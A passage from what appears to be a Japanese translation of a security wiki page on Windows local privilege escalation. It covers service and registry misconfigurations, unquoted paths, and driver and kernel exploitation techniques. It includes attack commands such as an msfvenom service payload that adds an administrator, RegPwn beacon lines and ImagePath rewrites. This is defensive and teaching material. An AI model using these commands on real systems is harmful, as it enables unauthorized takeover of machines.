3. サービスバイナリをペイロード、または有効な悪意あるサービスバイナリに置き換えます。
4. `sc stop <service_name> && sc start <service_name>`を使ってサービスを再起動します（または再起動／サービスのトリガーを待ちます）。

自動チェックに役立つツール：<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> 通常のユーザーがサービスを再起動できない場合は、起動時に自動起動するか、障害発生時に再起動する設定になっているか、またはそのサービスを利用するアプリケーションを通じて間接的に起動できるかを確認してください。

書き込み可能なサービス EXE でも、実行中のプロセスによってロックされている場合があります。**.NET Framework サービス**に書き込み可能な隣接ファイル `<service>.exe.config` がある場合、構成が不正だと次回の再起動時に CLR が失敗し、`Main()` の実行前に EXE のロックが解除されることがあります。プロセスが終了するとバイナリを置き換えられますが、実行にはその後のサービス起動が必要です。これは、EXE を置き換えずに書き込み可能な構成ファイルを使用する [AppDomainManager 構成の乗っ取り](dll-hijacking/index.html)に代わる方法です。バイナリを置き換えるには EXE への書き込みアクセスも必要であり、マネージドな置き換えファイルを起動するには有効な構成ファイルが必要です。<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>サービスレジストリの変更権限

サービスレジストリを変更できるか確認してください。\
次の方法で、サービス**レジストリ**に対する**権限**を**確認**できます：

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

元のアクセス許可テストは次のように記述されていました。

**Authenticated Users**または**NT AUTHORITY\INTERACTIVE** が`FullControl`アクセス許可を持っているか確認してください。持っている場合、サービスによって実行されるバイナリを変更できます。

特定のサービスキーに対して、**Authenticated Users**または**NT AUTHORITY\INTERACTIVE** が書き込み可能なレジストリ権限を持っているか確認します。ACLエントリがあるだけでは、実効アクセスがあるとは限りません。拒否エントリ、現在のトークン、継承された権限も考慮する必要があります。レジストリキーの権限は、サービスオブジェクトの`SERVICE_CHANGE_CONFIG`および`SERVICE_START`権限とは別です。権限昇格にはさらに、利用可能なサービス構成フィールド、サービスを起動する手段、より高い権限を持つサービスIDが必要です。Microsoftの[レジストリキーの権限](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights)と[サービスのアクセス権に関するリファレンス](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)を参照してください。

実行されるバイナリのパスを変更するには:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>レジストリシンボリックリンクの競合を利用した、任意のHKLM値への書き込み（ATConfig）

一部のWindowsアクセシビリティ機能はユーザーごとの**ATConfig**キーを作成します。このキーは後に、**SYSTEM**プロセスによってHKLMのセッションキーにコピーされます。レジストリの**シンボリックリンク競合**により、この特権付き書き込みを**任意のHKLMパス**にリダイレクトでき、任意のHKLM**値を書き込む**手段が得られます。<sup>[[18]](#references)</sup>

キーの場所（例: オンスクリーンキーボード`osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs`インストール済みのアクセシビリティ機能を列挙します。
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>`ユーザーが制御できる構成を保存します。
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>`ログオン時やセキュアデスクトップへの切り替え時に作成され、ユーザーが書き込み可能です。

悪用の流れ（CVE-2026-24291 / ATConfig）:

1. SYSTEMによって書き込ませたい値を**HKCU ATConfig**に設定します。
2. セキュアデスクトップへのコピーをトリガーします（例: **LockWorkstation**）。これによりATブローカーの処理が開始されます。
3. **競合に勝つ**ため、`C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`に**oplock**を設定します。oplockが発動したら、**HKLM Session ATConfig**キーを、保護されたHKLMターゲットを指す**レジストリリンク**に置き換えます。
4. SYSTEMが、攻撃者の指定した値をリダイレクト先のHKLMパスに書き込みます。

HKLMの任意の値に書き込めるようになったら、サービス構成値を上書きしてLPEにつなげます:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath`（EXE/コマンドライン）
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll`（DLL）

通常のユーザーが起動できるサービス（例: **`msiserver`**）を選び、書き込み後に起動します。**注:** 公開されているエクスプロイト実装では、競合処理の一環として**ワークステーションをロックします**。

ツールの例（RegPwn BOF / スタンドアロン）:<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>サービスレジストリのAppendData/AddSubdirectory権限

レジストリに対するこのアクセス許可がある場合、**そのレジストリの下にサブレジストリを作成できます**。Windows サービスの場合、**任意のコードを実行するのに十分です。**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>引用符で囲まれていないサービスパス

実行ファイルへのパスが引用符で囲まれていない場合、Windows は空白までの各部分を実行しようとします。

たとえば、パスが `C:\Program Files\Some Folder\Service.exe` の場合、Windows は次のファイルを実行しようとします。

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

組み込みの Windows サービスに属するものを除き、引用符で囲まれていないサービスパスをすべて一覧表示します。

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

この脆弱性は、metasploit を使って**検出および悪用できます**。`exploit/windows/local/trusted\_service\_path` metasploit を使ってサービスバイナリを手動で作成することもできます。

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>回復アクション

Windows では、サービスに障害が発生した場合に実行するアクションをユーザーが指定できます。この機能では、バイナリを指定するように設定できます。このバイナリを置き換え可能な場合、権限昇格が可能になることがあります。詳しくは[公式ドキュメント](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>)をご覧ください。

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>スケジュールされたタスクのスクリプト対象

`.bat` または `.cmd` ファイルを指定して `cmd.exe /c` を実行する有効なタスクでは、**アクション引数**で指定されたスクリプトと `cmd.exe` を確認します。PowerShell の `-File` など、インタープリターに明示的に渡されるファイル引数についても同様です。スケジュールされたバッチファイルに PowerShell の `-File` 呼び出しがそのまま記述されている場合は、参照先スクリプトの ACL も確認してください。変数、条件分岐、シェルの連結については手動で追跡する必要があります。呼び出し元が書き込み可能なスクリプトまたは親ディレクトリが、アカウントをまたぐ実行につながるのは、設定されたタスクのプリンシパルが呼び出し元と異なり、かつタスクが実際にそのアクションを実行する場合に限られます。追記のみ可能な ACL はスクリプトに影響することがありますが、それ以前の `exit` やその他の制御フローによって、追記した行が実行されない場合があります。権限昇格を主張する前に、有効な ACL、[タスクの実行コンテキスト](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks)、作業ディレクトリ、トリガー、アプリケーション制御ポリシーを確認してください。インベントリの作成では、スクリプトを変更したりタスクを開始したりしないでください。

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>アクセス可能なファイルの名前付きストリーム

NTFS では、読み取り可能なファイルに名前付きの `:$DATA` ストリームが含まれている場合があり、その内容は通常のディレクトリ一覧には表示されません。アクセス可能なバックアップまたは構成ファイルのうち、関連性の高い少数のファイルについて、内容を開く前にストリームの**名前とサイズ**を確認します。Windows では[`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)を通じて確認できます。また、PowerShell では[`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item)を使って確認できます。秘密情報を示唆するストリーム名は、あくまで調査の手がかりにすぎません。ファイルに対する実効的な読み取り権限、ファイルシステムのストリーム対応状況、ストリームに利用可能な認証情報が含まれているか、またその認証情報が実際にどのアカウントで認証されるかを確認してください。通常の列挙では、ストリームを再帰的にスキャンしたり、ストリームの内容を表示したりしないでください。

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>スケジュール実行される Windows Driver Kit ヘルパーの入力ファイル

オプションの Windows Driver Kit には `StandaloneRunner.exe` が含まれており、実行ディレクトリにある `command.txt`、`reboot.rsf`、およびプロジェクトの `working\rsf.rsf` ファイルを読み込むことができます。特権アカウントでこのヘルパーを起動するスケジュールタスクまたはサービスがある場合、ヘルパー実行ファイル自体が保護されていても、これらの入力ファイルへの低権限ユーザーの書き込み権限が、そのアカウントのコンテキストでのコマンド実行につながる可能性があります。特権で実行されるコンシューマーを確認し、サイドカーファイル**両方**を作成または変更できることを確認してください。ヘルパーが見つかっただけでは不十分です。

スケジュールタスクの場合は、アクションの[`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory)と、2つのサイドカーファイルのパスに設定された ACL を調べてください。タスクで作業ディレクトリが指定されていない場合、実行ファイルのディレクトリは確認すべき手掛かりにすぎず、タスクが入力ファイルを読み込む場所の証明にはなりません。プロジェクトの作業ファイルに関する前提条件も満たされている必要があります。SYSTEM と決めつけず、実際のタスクプリンシパルを確認してください。

## <span class="translation-source-anchor" id="applications"></span>アプリケーション

### <span class="translation-source-anchor" id="installed-applications"></span>インストール済みアプリケーション

**バイナリのアクセス許可**（上書きして権限昇格できる可能性があります）と、**フォルダー**のアクセス許可（[DLL ハイジャック](dll-hijacking/index.html)）を確認してください。

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Checkmk Windows エージェントの修復パス

[CVE-2024-0670](https://checkmk.com/werk/16361)の影響を受けるのは、以前の Checkmk Windows エージェントです。これらのエージェントはコマンドファイルを`C:\Windows\Temp`に書き込み、その後、置き換えに失敗すると、あらかじめ存在していた書き込み保護されたファイルを実行していました。ベンダーは 2.1.0p40、2.2.0p23、2.3.0b1、および 2.4.0b1 でこの問題を修正しました。インストールされている完全なパッチレベルと、影響を受けるエージェントの操作を実行できるかどうかを確認してください。`2.1`のようなブランチのみの表記では、脆弱性の有無を判断できません。列挙では、ファイルを作成したりエージェントコマンドを実行したりせずに、バージョン、サービスの状態、および Temp のアクセス許可を確認できます。

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>ADSelfService Plus の SAML サービスの確認

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html)の影響を受けたのは、ビルド 6210 以前の ADSelfService Plus です。ベンダーはビルド 6211 で修正しました。これは SAML SSO が**有効になっている、または以前有効だった**場合にのみ関係します。そのため、インストール済み製品のエントリやサービスパスは手掛かりであり、脆弱性の確定を示すものではありません。正確なビルド、SAML 構成の履歴、サービスへのネットワーク到達性、および実行アカウントを確認してください。このサービスを介したコード実行は、そのアカウントの権限を引き継ぎます。SYSTEM 権限で実行されるのは、SYSTEM で稼働しているインスタンスに限られます。製品の Backup ディレクトリに読み取り可能な `OfflineBackup_*.ezip` があっても、それは別個の暗号化バックアップに関する手掛かりであり、使用可能な認証情報やこの SAML の脆弱性を示す証拠ではありません。通常の列挙では展開せずに、そのパスとアクセス権を記録してください。

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Jenkins コントローラーとドメインアカウントの境界

Windows Jenkins コントローラーでは、ジョブの作成または構成の権限と、ジョブの起動権限を区別してください。[Jenkins のドキュメントでは、これらを個別の権限 `Job/Create`、`Job/Configure`、および `Job/Build` として説明しています](https://www.jenkins.io/doc/book/security/access-control/permissions/)。構成済みのスケジュールやリモートトリガーが別のビルド実行経路となる場合がありますが、有効になっており、実際にビルドが実行されることを確認してください。実行時のIDはコントローラーまたは選択したエージェントのものです。また、保存された資格情報を利用できるのは、ジョブがそのスコープにアクセスできる場合に限られます。これとは別に、`JENKINS_HOME` のメタデータへのアクセスを確認してください。Jenkins は資格情報のデータと暗号化キーを `credentials.xml`、`secrets/hudson.util.Secret`、`secrets/master.key` に保存します（[Jenkins のシークレットストレージ](https://www.jenkins.io/doc/developer/security/secrets/)）。これらが存在するだけではパスワードは判明しません。共有出力にシークレットを表示せず、**必要なファイルへの読み取りアクセス**と、別個のアカウント再利用経路を確認してください。そのアカウントに AD ユーザーオブジェクトの `scriptPath` 書き込み権限がある場合は、書き込み可能なスクリプトパスと、対象ユーザーとして実行される実際のログオンまたはスケジュール実行コンシューマーの存在を確認してから、ユーザー間の実行と判断してください。さらにグループを制御できるかどうかは、実効 AD 権限を個別に確認する必要があります。

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Azure Pipelines のセルフホステッドエージェントのID

Azure DevOps Server または Azure Pipelines プロジェクトでは、パイプラインの**作成または編集**権限と、パイプラインの**キューへの登録**および選択したエージェントプールの使用権限を区別してください。[Microsoft はパイプラインの権限](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops)と[プールの認可](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops)をそれぞれ別個に説明しています。権限の低いアカウントがスクリプトステップを送信し、そのパイプラインをセルフホステッド Windows エージェント上で実行できる場合、そのステップは[エージェントに構成されたオペレーティングシステムのアカウント](https://learn.microsoft.com/azure/devops/pipelines/agents/agents)として実行されます。ユーザー間の昇格や SYSTEM への移行を主張する前に、対象のパイプライン、ブランチ／リソースの制限、認可済みプール、実行可能なジョブ、エージェントサービスのIDを確認してください。エージェントがインストールされていること、プロジェクトのロール、またはリポジトリへの書き込み権限だけでは、手掛かりにすぎません。受動的な列挙中にビルドを開始することなく、権限とローカルのサービスメタデータを確認してください。

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Microsoft Entra Connect Sync の資格情報

[Microsoft は](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions)、同期サービスを実行して SQL データベースにアクセスする**ADSync サービスアカウント**と、構成された同期機能に応じてディレクトリ権限が異なる**AD DS コネクタアカウント**を区別しています。コネクタの資格情報はそのデータベースに暗号化して保存され、キーの素材は[ADSync サービスアカウントの DPAPI によって保護](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account)されます。同期サービスがインストールされていること、ローカル管理者を連想させるグループがあること、またはデータベースが見えることだけでは、復号可能な資格情報やドメイン昇格があるとは言えません。データベースの実際の読み取り権限、サービスアカウント／キーへのアクセス、インストール先と SQL の構成、構成済みのコネクタID、およびそのIDの実効 AD 権限を、それぞれ個別に確認してください。通常の列挙ではサービスとアクセスのメタデータだけを表示し、保存されたシークレットを照会したり表示したりしないでください。

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>プリンタードライバーのサポート DLL のアクセス許可

インストールされたプリンタードライバーは、サポート DLL を `C:\ProgramData` 配下に保持し、より高い権限で動作する印刷プロセスに読み込ませることがあります。プリンターの WMI 列挙が拒否される場合でも、親ディレクトリや再解析ポイントを含め、対象ドライバーディレクトリと DLL の ACL を確認してください。[Ricoh プリンタードライバーの問題 CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1)では、報告されたパスは`C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`でした。[元の報告](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/)では、`PrintIsolationHost.exe` による DLL の読み込みが説明されています。書き込み可能なACLはあくまで手がかりです。拒否エントリを考慮した実効的な書き込みアクセス権、該当ドライバーがインストールされ、特権IDでファイルを読み込むこと、またベンダーの更新済みドライバーやセキュリティプログラムによってインストールの問題が修正されているかを確認してください。ディレクトリ名やドライバーのバージョンだけから、脆弱性があると判断しないでください。

### <span class="translation-source-anchor" id="write-permissions"></span>書き込み権限

設定ファイルを変更して特定のファイルを読み取れるか、または管理者アカウントで実行されるバイナリ（schedtasks）を変更できるか確認してください。

システム内のフォルダー／ファイルの権限設定に不備がないか調べる方法は次のとおりです。

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Notepad++プラグインの自動読み込みによる永続化／実行

Notepad++は、`plugins`サブフォルダー内のプラグインDLLをすべて自動読み込みします。書き込み可能なポータブル版またはコピー版のインストールが存在する場合、悪意あるプラグインを配置すると、起動のたびに`notepad++.exe`内でコードが自動実行されます（`DllMain`やプラグインのコールバックからも実行されます）。

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>起動時に実行

**別のユーザーによって実行されるレジストリ項目やバイナリを上書きできるか確認してください。**\
**お読みください**：権限昇格に利用できる興味深い**自動実行の場所**について詳しく知るには、**次のページ**をご覧ください


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>ドライバー

ドライバーのメモリ破損プリミティブと、プリミティブ実行後の活用方法については、[Windows カーネル研究インデックス](../../binary-exploitation/windows-kernel-exploitation/README.md)から始めてください。ファイル操作の競合やアクセスチェックのバグについては、以下に引き続きリンクしています。

**不審なサードパーティ製ドライバーや脆弱なドライバー**がないか探します。

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

ドライバーが任意のカーネル読み取り／書き込みプリミティブ（設計の不十分なIOCTLハンドラーでよく見られます）を公開している場合、カーネルメモリからSYSTEMトークンを直接奪取して権限を昇格できます。<sup>[[13]](#references)</sup>手順を追った手法はこちらをご覧ください。

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Windowsカーネルの悪用に関する関連資料：

ユーザーが書き込み可能な読み取り／書き込みレジスターを持つカーネルモードのリングバッファー事例については、[USB MIDIのループ・ストリーミング版](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming)をご覧ください。

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

脆弱な呼び出しが攻撃者の制御下にあるObject Managerパスを開く競合状態のバグでは、検索を意図的に遅らせる（最大長のコンポーネントや深いディレクトリ階層を使う）ことで、時間枠をマイクロ秒単位から数十マイクロ秒に延ばせます。

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>キャンセルセーフキューのUAF、ページプールの情報漏えい、I/Oリングを使った攻撃への移行

WindowsカーネルのLPEチェーンは、個別には弱い2つのバグから構成できる場合があります。1つは、キューのロックが保持されたまま要求／CBDを解放する**キャンセルセーフキューのライフタイム競合**、もう1つは、`RtlCopyToUser`中に解放済みのページプール割り当て領域を漏えいさせる**コピー前のロック解放**です。<sup>[[29]](#references)</sup>

監査および悪用に関するメモ：

- **ロック中に解放し、その後キャンセル**：成功パスが**Acquire -> CompleteRequest/free -> Release**を実行する一方、キャンセルパスが**Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**を実行する箇所を探します。成功パスがCBDQ/CSQロックを解放する前に`FltCompletePendedPreOperation`／`FltpFreeIrpCtrl`に到達すると、`NtCancelIoFileEx -> IopCsqCancelRoutine`でブロックされていたスレッドが後から再開し、解放済みの`PFLT_CALLBACK_DATA`をドライバーの削除コールバックに渡してしまう可能性があります。
- 同じサイズの攻撃者制御下にあるページプール割り当てで、**解放済みのキューオブジェクトを再利用**します。`NPFS`のデータキューエントリーは、ペイロードとサイズを制御でき、後からパイプの読み取り／覗き見操作で調査できるため有用です。解放済みオブジェクトにリストリンクが埋め込まれている場合は、リンクを**ユーザーメモリ上の偽の要求ノードの循環リスト**で上書きします。これにより、ドライバーは元のリストヘッドで処理を終了せず、攻撃者が定義した要求構造体を繰り返し処理するようになります。
- **予測可能な書き込みを強化**：偽の要求によって、簿記処理の書き込み（タイムスタンプ／QPC／参照カウントに隣接するフィールド）で使われるネストされたコンテキストポインターを変更できる場合、**アドレスは制御できるが値は制御できない**カーネル書き込みが可能になることがあります。その場合は、最終的なコード／データポインターではなく、スプレーしたプールオブジェクトの**length/size**フィールドを狙い、その後、破損したオブジェクトから**ページプールの範囲外読み取り**が発生するまでスプレー対象を列挙します。
- **競合可能な情報漏えいパターン**：`ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)`を実行するシステムコールは、いずれも有力な候補です。攻撃者がコピーされるバッファーを拡大できる場合（たとえば、シリアライザーの最終割り当てサイズを増加させる多数のリスト／リソース項目を追加するなど）、信頼性が向上します。コピーが長くなるほど、必ずしもマシンをクラッシュさせずに置換可能な時間枠が広がるためです。
- **ポインターを多く含む補充先**：Windowsの**I/O ring**登録済みバッファー配列は、ページプールのサイズを攻撃者が制御でき（`8 * regBufferCnt`）、各要素がカーネルポインター（`_IOP_MC_BUFFER_ENTRY`）であるため、優れた情報漏えいターゲットです。これらの配列のいずれかをリークして周囲の`IORING_OBJECT`を復元し、**`RegBuffers`** と **`RegBuffersCount`** を破損させると、後続のI/O ring操作で攻撃者が偽造したエントリーが使用され、カーネルの任意読み書きが可能になります。利用可能な書き込みで安定したバイト値しか得られない場合（たとえば`KUSER_SHARED_DATA+0x14`から得られる値）、`0x0101010101010101`のような同じバイトが繰り返されるユーザーポインターを作るために**アラインされていない書き込みを重ね合わせ**、`VirtualAlloc`でメモリを割り当て、そこに偽造した登録済みバッファー配列を配置します。<sup>[[30]](#references)</sup>

有用なデバッグ指標：

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

破損したI/O ringからカーネルの任意読み書きを得たら、標準的なプリミティブ取得後の手順でSYSTEMトークンを窃取します：

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>レジストリハイブのメモリ破損プリミティブ

最新のハイブ脆弱性では、決定論的なレイアウトを整え、書き込み可能なHKLM/HKUの子孫キーを悪用し、メタデータの破損をカスタムドライバーなしでカーネルページプールのオーバーフローに変換できます。ここで一連の手順を詳しく説明します：

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>攻撃者が制御するパスによる`RtlQueryRegistryValues`のダイレクトモード型混同

一部のドライバーはユーザーモードからレジストリパスを受け取り、それが妥当なUTF-16文字列であることだけを検証した後、スタック上の`int readValue`などのスカラー変数を`RTL_QUERY_REGISTRY_DIRECT`で指定し、`RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)`を呼び出します。`RTL_QUERY_REGISTRY_TYPECHECK`が指定されていない場合、`EntryContext`は開発者が想定した型ではなく、レジストリの**実際の**型に従って解釈されます。

これにより、次の2つの有用なプリミティブが得られます。<sup>[[24]](#references)[[25]](#references)</sup>

- **混乱した代理／オラクル**：ユーザーが制御する絶対パス`\Registry\...`を使うと、ドライバーに攻撃者が選んだキーを照会させ、戻り値やログからキーの存在を漏えいさせたり、呼び出し元が直接アクセスできない値を読み取らせたりできる場合があります。
- **カーネルメモリ破損**：`&readValue`のようなスカラー型の書き込み先は、レジストリ値の型に応じて`REG_QWORD`、`UNICODE_STRING`、またはサイズ指定のバイナリバッファーとして型混同されます。

実際の悪用に関する注意点：

- **Windows 8以降の緩和策**：クエリが`RTL_QUERY_REGISTRY_DIRECT`を使い、`RTL_QUERY_REGISTRY_TYPECHECK`を指定せずに**信頼されていないハイブ**を参照すると、カーネル呼び出し元は`KERNEL_SECURITY_CHECK_FAILURE (0x139)`でクラッシュします。悪用可能性を保つには、値を`HKCU`の下に用意するのではなく、**信頼されたシステムハイブ内にある、攻撃者が書き込み可能なキー**を探します。
- **信頼されたハイブへの値の配置**：NtObjectManagerを使って`\Registry\Machine`配下の書き込み可能な子孫キーを列挙し、複製した**低整合性**トークンでもスキャンを再実行して、サンドボックス化されたコンテキストからアクセス可能なキーを見つけます。<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**：4バイトの`int`への8バイトの直接書き込みは、隣接するスタックデータを破損させ、近くのコールバック／関数ポインターを部分的に上書きする可能性があります。
- **`REG_SZ`／`REG_EXPAND_SZ`**：ダイレクトモードでは、`EntryContext`が`UNICODE_STRING`を指すことが前提です。コードがまず攻撃者の制御する`REG_DWORD`をスタック上のスカラー変数に読み込み、その後、同じバッファーを文字列読み取りに再利用する場合、攻撃者は`Length`／`MaximumLength`を制御し、`Buffer`ポインターにも部分的に影響を与えられるため、ある程度制御されたカーネル書き込みが可能になります。
- **`REG_BINARY`**：大きなバイナリデータの場合、ダイレクトモードでは `EntryContext` の最初の `LONG` を符号付きバッファサイズとして扱います。以前の `REG_DWORD` の読み取りによって、再利用されるスカラーに攻撃者が制御する**負の値**が残っていると、次の `REG_BINARY` クエリで攻撃者のバイト列が隣接するスタックスロットへ直接コピーされます。これはコールバックポインターを完全に上書きする最も簡単な手段となることがよくあります。

強力な探索パターン：**同じスタック変数に対し、初期化し直さずに異なる型のレジストリ読み取りを行う**。`RTL_REGISTRY_ABSOLUTE`、`RTL_QUERY_REGISTRY_DIRECT`、再利用される `EntryContext` ポインター、および最初のレジストリ読み取りによって2回目の読み取りを行うかどうかが決まるコードパスを検索します。

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>デバイスオブジェクトでの FILE_DEVICE_SECURE_OPEN の設定漏れを悪用する（LPE + EDR停止）

